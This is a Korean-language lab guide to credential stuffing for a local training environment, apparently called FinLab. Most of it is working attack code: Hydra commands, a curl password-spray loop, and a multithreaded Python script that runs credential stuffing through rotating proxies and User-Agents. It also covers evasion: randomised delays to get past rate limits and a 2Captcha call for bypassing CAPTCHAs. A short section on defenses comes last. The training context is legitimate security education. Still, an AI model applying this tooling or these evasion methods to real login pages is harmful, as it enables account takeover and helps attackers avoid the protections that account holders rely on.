# 🔓 Credential Stuffing 완전 가이드

## 📖 개념 이해

### Credential Stuffing vs Bruteforce

| 구분 | Credential Stuffing | Password Bruteforce |
|------|---------------------|---------------------|
| **공격 대상** | 소수 계정 (유출된 계정) | 단일 계정 |
| **비밀번호** | 많음 (유출된 조합) | 많음 (딕셔너리) |
| **IP** | 많음 (분산 공격) | 적음 (단일/소수) |
| **목표** | 계정 탈취 | 비밀번호 찾기 |
| **속도** | 빠름 (병렬) | 느림 (Rate Limit) |

### MITRE ATT&CK

- **T1110.004**: Brute Force - Credential Stuffing
- **기법**: 유출된 자격증명을 다른 서비스에서 시도
- **도구**: Hydra, Burp Intruder, 커스텀 스크립트

---

## 🎯 FinLab Credential Stuffing 시나리오

### 시나리오 1: 대량 계정 공격

```bash
# 25 개 IP × 8 계정 × 8 비밀번호 = 1,600 회 시도

# 사용자 목록
cat > users.txt << 'EOF'
admin
manager
devops
teller
user01
user02
user03
auditor
EOF

# 비밀번호 목록
cat > passwords.txt << 'EOF'
admin
password
1234
123456
finlab
finlab123
admin123
password123
EOF

# Proxy 목록 (IP 회전)
cat > proxies.txt << 'EOF'
10.1.1.100:8080
10.1.1.101:8080
10.1.1.102:8080
...
EOF

# Hydra로 공격
hydra -L users.txt -P passwords.txt \
  -o results.txt \
  -t 50 \
  http-post-form "localhost:9007/login:username=^USER^&password=^PASS^:Invalid"
```

### 시나리오 2: Password Spray

```bash
# 단일 비밀번호로 다수 계정 공격

# 비밀번호: "password"
# 계정: 100 개 이상

for user in $(seq -w 1 100 | sed 's/^/user/'); do
  curl -s -X POST "http://localhost:9007/login" \
    -d "username=$user&password=password" \
    -o /dev/null -w "%{http_code}\n"
done
```

### 시나리오 3: Real-world Credential Stuffing

```python
#!/usr/bin/env python3
"""
Real-world Credential Stuffing with Proxy Rotation
"""

import requests
from concurrent.futures import ThreadPoolExecutor
import random
import time

# 유출된 계정 목록 (실제 예시)
CREDENTIALS = [
    ("admin", "admin123"),
    ("admin", "password"),
    ("admin", "123456"),
    ("user01", "user01"),
    ("user01", "password123"),
    # ... 10,000+ 조합
]

# Proxy 목록
PROXIES = [
    "10.1.1.100:8080",
    "10.1.1.101:8080",
    "10.1.1.102:8080",
    # ... 100+ proxies
]

# User-Agent 목록
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X)",
    "curl/7.68.0",
]

def test_credential(username, password):
    """단일 자격증명 테스트"""
    proxy = random.choice(PROXIES)
    ua = random.choice(USER_AGENTS)
    
    headers = {
        "User-Agent": ua,
        "Content-Type": "application/x-www-form-urlencoded"
    }
    
    data = {
        "username": username,
        "password": password
    }
    
    try:
        resp = requests.post(
            "http://localhost:9007/login",
            headers=headers,
            data=data,
            proxies={"http": f"http://{proxy}", "https": f"http://{proxy}"},
            timeout=5
        )
        
        # 성공 확인
        if "dashboard" in resp.text.lower() or "welcome" in resp.text.lower():
            return {"success": True, "user": username, "pass": password}
        
    except Exception as e:
        pass
    
    return {"success": False}

def credential_stuffing(credentials, max_workers=50):
    """대량 Credential Stuffing"""
    results = []
    
    with ThreadPoolExecutor(max_workers=max_workers) as executor:
        futures = []
        for user, password in credentials:
            futures.append(executor.submit(test_credential, user, password))
            # Rate Limiting 회피
            time.sleep(random.uniform(0.1, 0.5))
        
        for future in futures:
            result = future.result()
            if result["success"]:
                results.append(result)
                print(f"✅ Found: {result['user']}:{result['pass']}")
    
    return results

if __name__ == "__main__":
    print("🚀 Starting Credential Stuffing Attack...")
    results = credential_stuffing(CREDENTIALS)
    print(f"\n📊 Results: {len(results)} valid credentials found")
```

---

## 🔍 탐지 회피 기법

### 1. IP 회전 (Proxy Rotation)

```python
import random

proxies = ["10.1.1.100:8080", "10.1.1.101:8080", ...]

def get_random_proxy():
    return random.choice(proxies)

# 각 요청마다 다른 IP 사용
proxy = get_random_proxy()
requests.post(url, proxies={"http": f"http://{proxy}"})
```

### 2. User-Agent 회전

```python
user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64)...",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)...",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X)...",
]

headers = {"User-Agent": random.choice(user_agents)}
```

### 3. Rate Limiting 우회

```python
import time
import random

# 랜덤 딜레이 (1-5 초)
time.sleep(random.uniform(1, 5))

# 지수 백오프
def exponential_backoff(attempt):
    delay = min(2 ** attempt, 60)  # 최대 60 초
    time.sleep(delay + random.uniform(0, 5))
```

### 4. CAPTCHA 우회

```bash
# 2Captcha API 사용
curl -X POST https://2captcha.com/in.php \
  -d "key=YOUR_API_KEY" \
  -d "method=userrecaptcha" \
  -d "googlekey=YOUR_SITE_KEY" \
  -d "pageurl=http://localhost:9007/login"
```

---

## 📊 실습 시나리오

### Level 1: 기본 Credential Stuffing

```bash
# 목표: 10 계정 × 10 비밀번호 = 100 회 시도
# 도구: Hydra
# 제한: 2 분 이내

hydra -L users.txt -P passwords.txt \
  -t 20 \
  http-post-form "localhost:9007/login:username=^USER^&password=^PASS^:Invalid"
```

### Level 2: Proxy 회전

```bash
# 목표: 50 계정 × 20 비밀번호 = 1,000 회 시도
# 도구: Python 스크립트
# 제한: Proxy 10 개 사용, 5 분 이내

python3 credential_stuffing_with_proxy.py
```

### Level 3: 탐지 회피

```bash
# 목표: Rate Limiting 있는 서비스 공격
# 도구: Python + Proxy + User-Agent 회전
# 제한: 10 회/분 초과 시 차단

python3 advanced_stuffing.py
```

---

## 🛡️ 방어 전략

### 1. Rate Limiting

```nginx
# Nginx Rate Limiting
limit_req_zone $binary_remote_addr zone=login_limit:10m rate=5r/m;

server {
    location /login {
        limit_req zone=login_limit burst=10 nodelay;
        proxy_pass http://backend;
    }
}
```

### 2. CAPTCHA

```html
<!-- Google reCAPTCHA v3 -->
<script src="https://www.google.com/recaptcha/api.js?render=YOUR_SITE_KEY"></script>
<script>
  grecaptcha.ready(function() {
    grecaptcha.execute('YOUR_SITE_KEY', {action: 'login'}).then(function(token) {
      // Token을 서버로 전송
    });
  });
</script>
```

### 3. MFA (Multi-Factor Authentication)

```yaml
# TOTP 기반 2FA
- Google Authenticator
- Authy
- Microsoft Authenticator
```

### 4. 이상 탐지

```python
# FinLab 탐지 스크립트 사용
python3 finlab_credential_stuffing_detector.py \
  --log-file /var/log/nginx/access.log \
  --time-window 10 \
  --mode live
```

---

## 📚 추가 학습 자료

### 도구
- [Hydra](https://github.com/vanhauser-thc/thc-hydra) - 18k+ stars
- [Burp Suite](https://portswigger.net/burp) - 프로급
- [FFUF](https://github.com/ffuf/ffuf) - 10k+ stars

### Payload
- [SecLists](https://github.com/danielmiessler/SecLists) - 32k+ stars
- [RockYou.txt](https://github.com/danielmiessler/SecLists/blob/master/Passwords/Leaked-Databases/rockyou.txt)

### 실습
- [OWASP Juice Shop](https://github.com/juice-shop/juice-shop) - 17k+ stars
- [DVWA](https://github.com/digininja/DVWA) - 12k+ stars
- [TryHackMe](https://tryhackme.com/) - Brute Force 룸

---

*Created: 2026-12-01*  
*Environment: FinLab Docker Compose*  
*MITRE ATT&CK: T1110.004*